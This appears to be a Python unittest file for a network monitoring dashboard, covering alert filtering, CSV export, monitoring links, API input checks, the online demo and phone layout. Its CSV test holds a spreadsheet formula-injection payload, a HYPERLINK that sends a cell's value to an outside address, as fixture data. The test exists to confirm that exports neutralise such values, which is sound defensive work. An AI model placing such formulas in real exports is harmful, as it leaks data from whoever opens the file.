"""API views follow the building filter the same way on every screen."""
import json
import os
import shutil
import subprocess
import sys
import threading
import time
import types
from unittest import mock
import unittest
import urllib.error
import urllib.parse
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path

APP = Path(__file__).resolve().parent.parent / "cockpit" / "app"
sys.path.insert(0, str(APP))


class AlertsFollowBuildingFilter(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        import importlib
        os.environ["COCKPIT_AUTH"] = "off"
        import auth
        importlib.reload(auth)
        import main
        cls.main = main
        nodes = {
            "a1": {"id": "a1", "name": "SRV-A", "ip": "192.0.2.10", "site": "Site A"},
            "b1": {"id": "b1", "name": "PRN-B", "ip": "198.51.100.20", "site": "Site B"},
        }
        alerts = [
            {"name": "Down", "severity": "critical", "node": "a1", "source": "Prometheus", "since": 1},
            {"name": "Paper", "severity": "warning", "node": "b1", "source": "Prometheus", "since": 2},
        ]
        mdl = types.SimpleNamespace(nodes=nodes)
        cls._saved = dict(main._cache)
        main._cache.update(t=time.time() + 3600, model=mdl, live={"alerts": alerts})
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), main.Handler)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.srv.server_close()
        cls.main._cache.clear()
        cls.main._cache.update(cls._saved)

    def names(self, site=None):
        q = "?site=" + urllib.parse.quote(site) if site else ""
        with urllib.request.urlopen(f"http://127.0.0.1:{self.srv.server_address[1]}/api/alerts{q}", timeout=5) as r:
            return sorted(a["name"] for a in json.load(r)["alerts"])

    def test_all_buildings(self):
        self.assertEqual(self.names(), ["Down", "Paper"])

    def test_one_building(self):
        self.assertEqual(self.names("Site B"), ["Paper"])
        self.assertEqual(self.names("Site A"), ["Down"])


class InventoryCsv(unittest.TestCase):
    def test_names_from_the_network_are_never_spreadsheet_formulas(self):
        # Any machine can announce a NetBIOS or DNS name; opened in Excel or LibreOffice it must stay text.
        import main
        rows = [{"status": "up", "name": "=HYPERLINK(\"http://198.51.100.7/?x=\"&E2,\"Open\")", "netbios": "+1+cmd",
                 "dns": "@SUM(1)", "os": "-2+3", "vendor": "\tTab", "ip": "192.0.2.9", "sources": "scan"}]
        with mock.patch.object(main, "current", return_value=(None, None)), mock.patch.object(main.M, "inventory", return_value=rows):
            text = main.inventory_csv()
        line = text.splitlines()[1]
        for cell in line.split(";"):
            self.assertFalse(cell.lstrip('"')[:1] in ("=", "+", "-", "@", "\t"), line)
        self.assertIn("'=HYPERLINK", line)
        self.assertIn("192.0.2.9", line)


class DeviceSheetLinks(unittest.TestCase):
    FEATS = {"grafana_url": "http://192.0.2.5:3000", "zabbix": {"url": "http://192.0.2.5:8081"}}

    def test_names_from_the_network_stay_inside_their_filter(self):
        # a NetBIOS, DNS or agent name may hold "&", "#" or spaces: the Zabbix and Grafana filters must keep it whole
        import main
        from urllib.parse import parse_qs, urlparse
        n = {"id": "ip:192.0.2.20", "name": "R&D #2 srv", "ip": "192.0.2.20", "agent": "R&D #2 srv", "role": "switch"}
        links = {l["label"]: l["url"] for l in main.node_links(n, self.FEATS)}
        zbx = urlparse(links["Zabbix"])
        self.assertEqual(parse_qs(zbx.query)["name"], ["R&D #2 srv"])
        self.assertEqual(zbx.fragment, "")
        self.assertEqual(parse_qs(urlparse(links["Métriques (Grafana)"]).query)["var-instance"], ["R&D #2 srv"])
        self.assertEqual(parse_qs(urlparse(links["Logs (Grafana)"]).query)["var-host"], ["R&D #2 srv"])
        self.assertEqual(links["Interface web"], "https://192.0.2.20")

    def test_web_interface_link_only_for_a_real_address(self):
        import main
        n = {"id": "x", "name": "sw", "ip": "198.51.100.9/evil", "role": "switch"}
        self.assertNotIn("Interface web", [l["label"] for l in main.node_links(n, {"grafana_url": "", "zabbix": None})])


class AiRequestInput(unittest.TestCase):
    def test_id_that_is_not_text_is_a_client_error(self):
        import importlib
        os.environ["COCKPIT_AUTH"] = "off"
        import auth
        importlib.reload(auth)
        import main
        srv = ThreadingHTTPServer(("127.0.0.1", 0), main.Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            for body in (b'{"id": ["a"]}', b'{"id": {"a": 1}}'):
                req = urllib.request.Request(f"http://127.0.0.1:{srv.server_address[1]}/api/ai/explain", data=body,
                                             method="POST", headers={"Content-Type": "application/json"})
                with self.assertRaises(urllib.error.HTTPError) as e:
                    urllib.request.urlopen(req, timeout=5)
                self.assertEqual(e.exception.code, 400, body)
        finally:
            srv.shutdown()
            srv.server_close()


class TopologyCounters(unittest.TestCase):
    def test_counters_add_up_to_the_total(self):
        # demo, all buildings: "78 devices, 68 OK, 1 down, 3 warnings, 5 absent" - the device that is off was in none
        js = (APP.parent / "static" / "topo.js").read_text(encoding="utf-8")
        stats = js[js.index('$("#topo-stats").innerHTML'):]
        stats = stats[:stats.index("`;") + 2]
        for key in ("s.up", "s.down", "s.warning", "s.absent", "s.off"):
            self.assertIn(key, stats)


class OnlineDemo(unittest.TestCase):
    def test_every_screen_call_is_recorded_for_the_online_demo(self):
        import re
        root = APP.parent.parent
        used = set()
        for js in (root / "cockpit" / "static").glob("*.js"):
            used |= set(re.findall(r"[\"`]api/([a-z]+)(?=[\"`?])", js.read_text(encoding="utf-8")))
        build = (root / "scripts" / "build_pages_demo.py").read_text(encoding="utf-8")
        recorded = set(re.findall(r'"([a-z]+)"', build[build.index("for name in ("):build.index("for s in sites")]))
        handled = {"node", "ai", "rescan", "login", "logout", "ack", "mute"}   # recorded per device / answered by the shim / never in the demo
        self.assertEqual(sorted(used - recorded - handled), [])

    def test_disks_are_a_percentage_in_the_demo(self):
        # The demo answered the size of the disks to the question "how full are they": 50000000000 % in TV mode
        import re
        import sys
        sys.path.insert(0, str(APP.parent))
        from app import sources
        demo = (APP.parent.parent / "demo" / "demo.py").read_text(encoding="utf-8")
        body = demo[demo.index("def prom_query(q):"):demo.index("\ndef prom_range(")]
        space = {"re": re, "vec": lambda rows: rows, "targets": lambda kind: [], "AGENTS": [("SRV", "10.10.0.9", "windows")], "DOWN": set(), "ABSENT": set(),
                 "_vol": lambda *a: ["D:"], "DISK_SIZE": {}, "MET": {"SRV": {"disk": 41.0}}}
        exec(body, space)
        self.assertEqual(space["prom_query"](sources.DISK), [({"instance": "SRV"}, 41.0)])


SHIM_RUN = r"""
const vm = require("vm"), fs = require("fs");
const [file, width, uiLang, browserLang] = process.argv.slice(1);
const listeners = {}, made = [], view = { style: {} };
const sandbox = {
  fetch: () => new Promise(() => {}), TextEncoder, URL, Response: function () {},
  location: { href: "https://example.test/netcockpit/", origin: "https://example.test" },
  navigator: { language: browserLang },
  matchMedia: (q) => ({ matches: Number(width) <= Number(/max-width: (\d+)px/.exec(q)[1]), addEventListener() {} }),
  document: {
    addEventListener: (ev, fn) => { listeners[ev] = fn; },
    createElement: () => { const el = { style: {} }; made.push(el); return el; },
    getElementById: (id) => (id === "view" ? view : null),
    body: { appendChild() {} },
  },
};
sandbox.window = sandbox;
const ctx = vm.createContext(sandbox);
vm.runInContext(fs.readFileSync(file, "utf8"), ctx);
vm.runInContext(`const I18n = { lang: ${JSON.stringify(uiLang)} };`, ctx);   // like i18n.js: a global constant
listeners.DOMContentLoaded();
const b = made[0];
const css = Object.fromEntries((b.style.cssText || "").split(";").filter(Boolean).map((d) => d.split(":").map((x) => x.trim())));
console.log(JSON.stringify({ bottom: b.style.bottom || css.bottom, text: b.textContent, viewPad: view.style.paddingBottom || "" }));
"""


@unittest.skipUnless(shutil.which("node"), "node not installed")
class OnlineDemoBanner(unittest.TestCase):
    """The "Live demo" banner of the online demo (scripts/demo-shim.js)."""

    def banner(self, width, ui_lang="en", browser_lang="en-US"):
        shim = APP.parent.parent / "scripts" / "demo-shim.js"
        out = subprocess.run(["node", "-e", SHIM_RUN, str(shim), str(width), ui_lang, browser_lang],
                             capture_output=True, text=True, timeout=30, check=True).stdout
        return json.loads(out)

    def test_banner_stays_above_the_phone_navigation(self):
        # measured with Playwright at 390x844: the banner covered every icon of the bottom navigation bar (56 px high)
        b = self.banner(390)
        self.assertGreaterEqual(int(b["bottom"].rstrip("px")), 56 + 8)
        self.assertTrue(b["viewPad"])   # the end of each screen is not hidden under the banner either

    def test_banner_keeps_its_corner_on_a_computer(self):
        self.assertEqual(self.banner(1440)["bottom"], "16px")

    def test_banner_speaks_the_interface_language(self):
        self.assertIn("Démo en ligne", self.banner(1440, "fr", "en-US")["text"])
        self.assertIn("Live demo", self.banner(1440, "en", "fr-FR")["text"])


class Phone(unittest.TestCase):
    def test_touch_targets_are_at_least_40px_high_on_phones(self):
        # measured with Playwright at 390x844: chips, small buttons and the AI button were 26-30 px high
        css = (APP.parent / "static" / "style.css").read_text(encoding="utf-8")
        phone = css[css.index("@media (max-width: 760px)"):]
        phone = phone[:phone.index("@media (prefers-reduced-motion")]
        self.assertRegex(phone, r"\.chip, button\.sm, button\.ai, \.site-chip \{ min-height: 40px;")

    def test_nothing_runs_off_a_phone_screen(self):
        # measured with Playwright at 390 px: search results from -139 to 301 px, the Services, Switches and Setup
        # screens 479, 407 and 425 px wide (tables and a long Telegram address)
        css = (APP.parent / "static" / "style.css").read_text(encoding="utf-8")
        phone = css[css.index("@media (max-width: 760px)"):]
        phone = phone[:phone.index("@media (prefers-reduced-motion")]
        self.assertRegex(phone, r"#search-results \{ position: fixed;[^}]*left: 12px; right: 12px; width: auto;")
        self.assertRegex(phone, r"\.panel > table\.t \{ display: block; overflow-x: auto; \}")
        self.assertRegex(phone, r"\.st-how code \{ overflow-wrap: anywhere; \}")


if __name__ == "__main__":
    unittest.main()
